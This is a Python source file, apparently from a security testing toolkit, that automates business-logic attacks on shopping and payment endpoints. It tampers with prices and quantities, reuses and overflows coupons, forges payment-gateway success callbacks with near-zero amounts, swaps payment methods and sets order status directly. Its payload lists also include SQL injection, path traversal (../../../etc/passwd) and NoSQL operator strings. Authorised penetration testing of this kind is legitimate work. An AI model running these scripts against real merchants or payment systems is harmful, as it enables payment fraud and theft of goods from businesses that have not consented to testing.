"""
BBRAH Business Logic Attack Engine — Payments & Workflows
===========================================================
Sources:
  - Business Logic Vulnerabilities (aquilax.ai, 2026-03-17):
    Price manipulation, race conditions, workflow bypass
  - Exploiting Business Logic Flaws (Undercode Testing, 2025-07-18):
    Price tampering, coupon logic, quantity limits bypass
  - PAYGoat: deliberately insecure banking app for BL testing

Attack vectors:
  1. Price manipulation (negative quantity, parameter tampering)
  2. Coupon/discount abuse (stacking, percentage bypass)
  3. Payment gateway bypass (amount modification after validation)
  4. Workflow state skipping (order before payment)
  5. Subscription tier hopping (plan downgrade/upgrade race)
"""

import re, json, random
from dataclasses import dataclass, field
from enum import Enum
from typing import Any, Dict, List, Optional, Tuple
from urllib.parse import urljoin

import requests


# ═══════════════════════════════════════════════════════════════
# 1. PRICE MANIPULATION DETECTOR
# ═══════════════════════════════════════════════════════════════

class PriceManipulator:
    """
    Test for price manipulation vulnerabilities.
    Common techniques:
      - Negative quantity
      - Price parameter in request body
      - Discount stacking
      - Currency switching
      - Decimal truncation
    """

    PRICE_PARAM_NAMES = [
        "price", "amount", "total", "cost", "fee", "value",
        "unit_price", "item_price", "subtotal", "grand_total",
    ]

    MANIPULATION_PAYLOADS = [
        # Negative values
        -1, -0.01, -100, -999999,
        # Zero
        0, 0.0, 0.00,
        # Tiny values
        0.01, 0.001, 0.0001,
        # Overflow
        999999999999,
        # String injection
        "0 or true", "1; DROP TABLE",
        # Type confusion
        "free", "null", "undefined",
        # Array/object injection
        [0], {"$gt": 0},
    ]

    def __init__(self, session: requests.Session = None):
        self.session = session or requests.Session()

    def detect_price_params(self, response_text: str) -> List[str]:
        """Detect potential price-related parameters in HTTP response."""
        found = []
        for param in self.PRICE_PARAM_NAMES:
            if re.search(rf'["\']?{param}["\']?\s*[:=]\s*[\d.]+', response_text, re.IGNORECASE):
                found.append(param)
        return found

    def test_negative_quantity(self, cart_url: str, product_id: str,
                                auth_header: str) -> Dict[str, Any]:
        """Test if negative quantity reduces total price."""
        payloads = [
            {"product_id": product_id, "quantity": -1},
            {"product_id": product_id, "quantity": -100},
        ]
        results = []
        for payload in payloads:
            try:
                resp = self.session.post(
                    cart_url,
                    json=payload,
                    headers={"Authorization": auth_header},
                    timeout=10,
                )
                results.append({
                    "payload": payload,
                    "status": resp.status_code,
                    "response": resp.text[:300],
                })
            except requests.RequestException:
                pass
        return {"test": "negative_quantity", "results": results}

    def test_price_parameter_injection(self, checkout_url: str,
                                         order_data: Dict[str, Any],
                                         auth_header: str) -> Dict[str, Any]:
        """Test if a price parameter in the checkout request overrides server-side calculation."""
        results = []
        for param in self.PRICE_PARAM_NAMES:
            tampered = {**order_data, param: 0.01}
            try:
                resp = self.session.post(
                    checkout_url,
                    json=tampered,
                    headers={"Authorization": auth_header},
                    timeout=10,
                )
                if resp.status_code == 200:
                    results.append({
                        "param": param,
                        "tampered_value": 0.01,
                        "status": resp.status_code,
                        "response_snippet": resp.text[:200],
                    })
            except requests.RequestException:
                pass
        return {"test": "price_param_injection", "results": results}


# ═══════════════════════════════════════════════════════════════
# 2. COUPON/DISCOUNT ABUSE DETECTOR
# ═══════════════════════════════════════════════════════════════

class CouponAbuseDetector:
    """
    Test for coupon and discount logic flaws.
    Techniques:
      - Stack multiple coupons
      - Apply expired coupons
      - Percentage overflow (>100%)
      - Reuse single-use coupons
      - Apply coupon to already-discounted items
    """

    COUPON_PAYLOADS = [
        # Stacking
        "WELCOME10,PROMO20,SAVE50",
        # Excess percentage
        "DISCOUNT100", "OFF200", "SAVE999",
        # SQL-like injection
        "' OR '1'='1", "'; DROP TABLE coupons--",
        # Special characters
        "../../../etc/passwd",
        # Regex bypass
        ".*", "SAVE*",
        # Empty/null
        "", "null", "undefined",
    ]

    def __init__(self, session: requests.Session = None):
        self.session = session or requests.Session()

    def test_coupon_reuse(self, apply_coupon_url: str, coupon_code: str,
                            auth_header: str, times: int = 5) -> Dict[str, Any]:
        """Apply the same coupon multiple times."""
        successes = []
        for i in range(times):
            try:
                resp = self.session.post(
                    apply_coupon_url,
                    json={"code": coupon_code},
                    headers={"Authorization": auth_header},
                    timeout=5,
                )
                if resp.status_code == 200 and "success" in resp.text.lower():
                    successes.append(i + 1)
            except requests.RequestException:
                pass
        return {
            "test": "coupon_reuse",
            "coupon": coupon_code,
            "successful_applications": len(successes),
            "vulnerable": len(successes) > 1,
        }

    def test_percentage_overflow(self, apply_coupon_url: str,
                                   auth_header: str) -> Dict[str, Any]:
        """Test if percentage-based coupons can exceed 100% discount."""
        overflow_codes = [
            "100OFF", "200PERCENT", "FREE100",
            "DISCOUNT999", "TOTALOFF",
        ]
        results = []
        for code in overflow_codes:
            try:
                resp = self.session.post(
                    apply_coupon_url,
                    json={"code": code},
                    headers={"Authorization": auth_header},
                    timeout=5,
                )
                if resp.status_code == 200:
                    results.append({"code": code, "accepted": True})
            except requests.RequestException:
                pass
        return {
            "test": "percentage_overflow",
            "accepted_codes": results,
            "vulnerable": len(results) > 0,
        }


# ═══════════════════════════════════════════════════════════════
# 3. PAYMENT GATEWAY BYPASS DETECTOR
# ═══════════════════════════════════════════════════════════════

class PaymentBypassDetector:
    """
    Test payment gateway integrity.
    Techniques:
      - Modify amount after gateway redirect
      - Skip payment step entirely
      - Use test/demo mode in production
      - Currency manipulation
      - Payment method swap race condition
    """

    def __init__(self, session: requests.Session = None):
        self.session = session or requests.Session()

    def test_amount_tampering_after_gateway(self, callback_url: str,
                                              original_amount: float,
                                              auth_header: str) -> Dict[str, Any]:
        """Modify the amount in the payment gateway callback."""
        tampered_amounts = [0.01, 0.00, -original_amount, original_amount * 0.001]
        results = []
        for amount in tampered_amounts:
            try:
                resp = self.session.post(
                    callback_url,
                    json={
                        "status": "success",
                        "transaction_id": f"txn_{random.randint(100000, 999999)}",
                        "amount": amount,
                    },
                    headers={"Authorization": auth_header},
                    timeout=10,
                )
                if resp.status_code == 200:
                    results.append({
                        "tampered_amount": amount,
                        "accepted": True,
                        "response": resp.text[:200],
                    })
            except requests.RequestException:
                pass
        return {
            "test": "amount_tampering_after_gateway",
            "original_amount": original_amount,
            "results": results,
            "vulnerable": len(results) > 0,
        }

    def test_skip_payment_step(self, order_complete_url: str,
                                 order_id: str, auth_header: str) -> Dict[str, Any]:
        """Try to access order completion endpoint directly without payment."""
        try:
            resp = self.session.post(
                order_complete_url,
                json={"order_id": order_id, "status": "completed"},
                headers={"Authorization": auth_header},
                timeout=10,
            )
            vulnerable = resp.status_code == 200 and "paid" not in resp.text.lower()
            return {
                "test": "skip_payment",
                "order_id": order_id,
                "status_code": resp.status_code,
                "vulnerable": vulnerable,
                "response": resp.text[:300],
            }
        except requests.RequestException as e:
            return {"test": "skip_payment", "error": str(e), "vulnerable": False}

    def test_payment_method_swap(self, checkout_url: str,
                                   order_data: Dict[str, Any],
                                   auth_header: str) -> Dict[str, Any]:
        """Change payment method to a zero-cost option."""
        methods = ["cash_on_delivery", "invoice", "bank_transfer",
                    "free_trial", "test_mode", "admin_override"]
        results = []
        for method in methods:
            tampered = {**order_data, "payment_method": method}
            try:
                resp = self.session.post(
                    checkout_url,
                    json=tampered,
                    headers={"Authorization": auth_header},
                    timeout=10,
                )
                if resp.status_code == 200:
                    results.append({
                        "method": method,
                        "accepted": True,
                        "response_snippet": resp.text[:200],
                    })
            except requests.RequestException:
                pass
        return {
            "test": "payment_method_swap",
            "results": results,
            "vulnerable": any("payment" not in r.get("response_snippet", "").lower()
                             for r in results),
        }


# ═══════════════════════════════════════════════════════════════
# 4. WORKFLOW STATE SKIPPER
# ═══════════════════════════════════════════════════════════════

class WorkflowSkipper:
    """
    Test for workflow state bypass vulnerabilities.
    Techniques:
      - Jump to final state from initial state
      - Modify order status directly
      - Skip verification steps
      - Replay completed actions
    """

    STATE_TRANSITIONS = {
        "shopping": ["/cart", "/checkout", "/payment", "/confirmation"],
        "account": ["/register", "/verify-email", "/setup-2fa", "/dashboard"],
        "order": ["/create", "/review", "/pay", "/ship", "/deliver"],
    }

    def __init__(self, session: requests.Session = None):
        self.session = session or requests.Session()

    def test_state_jump(self, base_url: str, workflow: str,
                          auth_header: str) -> Dict[str, Any]:
        """Try to jump directly to the final state of a workflow."""
        urls = self.STATE_TRANSITIONS.get(workflow, [])
        if len(urls) < 2:
            return {"test": "state_jump", "error": "Unknown workflow"}

        target_url = urljoin(base_url, urls[-1])
        try:
            resp = self.session.get(
                target_url,
                headers={"Authorization": auth_header},
                timeout=10,
                allow_redirects=False,
            )
            # 200 without redirect to earlier step = potential bypass
            vulnerable = resp.status_code == 200 and "redirect" not in resp.text.lower()
            return {
                "test": "state_jump",
                "workflow": workflow,
                "target": target_url,
                "status_code": resp.status_code,
                "vulnerable": vulnerable,
                "response": resp.text[:300],
            }
        except requests.RequestException as e:
            return {"test": "state_jump", "error": str(e), "vulnerable": False}

    def test_order_status_override(self, order_url: str, order_id: str,
                                     target_status: str,
                                     auth_header: str) -> Dict[str, Any]:
        """Try to directly set an order to a privileged status."""
        payloads = [
            {"status": target_status},
            {"order_status": target_status},
            {"state": target_status},
        ]
        results = []
        for payload in payloads:
            try:
                resp = self.session.put(
                    f"{order_url}/{order_id}",
                    json=payload,
                    headers={"Authorization": auth_header},
                    timeout=10,
                )
                if resp.status_code == 200:
                    results.append({"payload": payload, "accepted": True})
            except requests.RequestException:
                pass
        return {
            "test": "order_status_override",
            "order_id": order_id,
            "results": results,
            "vulnerable": len(results) > 0,
        }


# ═══════════════════════════════════════════════════════════════
# 5. ORCHESTRATOR — Full Business Logic Test Suite
# ═══════════════════════════════════════════════════════════════

class BusinessLogicTestSuite:
    """
    Comprehensive business logic vulnerability scanner.
    Orchestrates: Price manipulation → Coupon abuse → Payment bypass → Workflow skip.
    """

    def __init__(self, base_url: str, auth_header: str = ""):
        self.base_url = base_url.rstrip("/")
        self.auth_header = auth_header
        self.session = requests.Session()
        if auth_header:
            self.session.headers["Authorization"] = auth_header

        self.price_manipulator = PriceManipulator(self.session)
        self.coupon_abuser = CouponAbuseDetector(self.session)
        self.payment_bypasser = PaymentBypassDetector(self.session)
        self.workflow_skipper = WorkflowSkipper(self.session)

        self.findings: List[Dict[str, Any]] = []

    def run_full_suite(self, cart_url: str = "/cart",
                        checkout_url: str = "/checkout",
                        coupon_url: str = "/coupon/apply",
                        payment_callback_url: str = "/payment/callback",
                        order_url: str = "/orders",
                        product_id: str = "1") -> Dict[str, Any]:
        """Execute the complete business logic vulnerability test suite."""

        # 1. Price manipulation
        neg_qty = self.price_manipulator.test_negative_quantity(
            f"{self.base_url}{cart_url}", product_id, self.auth_header
        )
        if self._has_finding(neg_qty):
            self.findings.append({"category": "price_manipulation", **neg_qty})

        # 2. Coupon abuse
        coupon_reuse = self.coupon_abuser.test_coupon_reuse(
            f"{self.base_url}{coupon_url}", "WELCOME10", self.auth_header
        )
        if coupon_reuse.get("vulnerable"):
            self.findings.append({"category": "coupon_abuse", **coupon_reuse})

        # 3. Payment bypass
        payment_bypass = self.payment_bypasser.test_amount_tampering_after_gateway(
            f"{self.base_url}{payment_callback_url}", 99.99, self.auth_header
        )
        if payment_bypass.get("vulnerable"):
            self.findings.append({"category": "payment_bypass", **payment_bypass})

        # 4. Workflow skip
        state_jump = self.workflow_skipper.test_state_jump(
            self.base_url, "shopping", self.auth_header
        )
        if state_jump.get("vulnerable"):
            self.findings.append({"category": "workflow_skip", **state_jump})

        return {
            "total_findings": len(self.findings),
            "findings": self.findings,
        }

    @staticmethod
    def _has_finding(test_result: Dict) -> bool:
        """Determine if a test result constitutes a finding."""
        results = test_result.get("results", [])
        return len(results) > 0

    def generate_report(self) -> str:
        """Generate a Markdown report."""
        report = "# Business Logic Vulnerability Report\n\n"
        for f in self.findings:
            report += f"## {f['category']}\n"
            report += f"```json\n{json.dumps(f, indent=2, default=str)[:500]}\n```\n\n"
        return report


# ── Quick demo ─────────────────────────────────────────────────
if __name__ == "__main__":
    suite = BusinessLogicTestSuite("https://httpbin.org", "Bearer test")
    print("Business Logic Test Suite initialized.")
    print(f"Price params detected: {PriceManipulator.PRICE_PARAM_NAMES[:5]}...")
